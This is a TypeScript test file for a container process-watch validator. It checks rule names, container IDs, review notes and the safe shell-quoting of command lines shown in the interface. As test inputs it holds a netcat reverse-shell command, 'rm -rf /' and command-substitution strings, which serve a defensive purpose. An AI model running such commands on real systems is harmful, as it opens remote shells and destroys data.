import { describe, expect, it } from 'vitest';
import {
  CONTAINER_ID,
  checkReviewNote,
  commandLine,
  isProcessRule,
  MAX_NOTE,
  quoteArgument,
  shortCommandLine,
} from './processWatchValidation';

/** The process watch's shared rules and how a command line is shown (T038). */

describe('processWatchValidation', () => {
  it('knows the rules and nothing else', () => {
    expect(isProcessRule('webRuntimeShell')).toBe(true);
    expect(isProcessRule('poolConnection')).toBe(true);
    expect(isProcessRule('rm -rf /')).toBe(false);
    expect(isProcessRule(3)).toBe(false);
  });

  it('takes only a full container id for Kill and Stop', () => {
    expect(CONTAINER_ID.test('a'.repeat(64))).toBe(true);
    expect(CONTAINER_ID.test('shop-web-1')).toBe(false);
    expect(CONTAINER_ID.test(`${'a'.repeat(64)}\n`)).toBe(false);
  });

  it('trims a note, drops an empty one and refuses a long one', () => {
    expect(checkReviewNote('  ours  ')).toEqual({ ok: true, value: 'ours' });
    expect(checkReviewNote('   ')).toEqual({ ok: true });
    expect(checkReviewNote(undefined)).toEqual({ ok: true });
    expect(checkReviewNote('x'.repeat(MAX_NOTE + 1)).ok).toBe(false);
  });

  it('shows plain arguments as they are and quotes the rest, invisible characters spelled out', () => {
    expect(quoteArgument('/usr/bin/php-fpm')).toBe('/usr/bin/php-fpm');
    expect(quoteArgument('a b')).toBe("'a b'");
    expect(quoteArgument("it's")).toBe("'it'\\''s'");
    expect(quoteArgument('$(rm -rf /)')).toBe("'$(rm -rf /)'");
    expect(quoteArgument('`id`')).toBe("'`id`'");
    expect(quoteArgument('one\ntwo\t\u001b[31m')).toBe("'one\\ntwo\\t\\x1b[31m'");
    expect(quoteArgument('')).toBe("''");
  });

  it('joins a command line and cuts it with an ellipsis', () => {
    const argv = ['sh', '-c', 'nc 203.0.113.9 4444 -e /bin/sh'];

    expect(commandLine(argv)).toBe("sh -c 'nc 203.0.113.9 4444 -e /bin/sh'");
    expect(commandLine(['nginx: worker process'])).toBe('nginx: worker process');
    expect(commandLine(['a\u001b[2Jb'])).toBe('a\\x1b[2Jb');
    expect(shortCommandLine(argv, 12)).toBe("sh -c 'nc 2…");
    expect(shortCommandLine(argv)).toBe(commandLine(argv));
  });
});
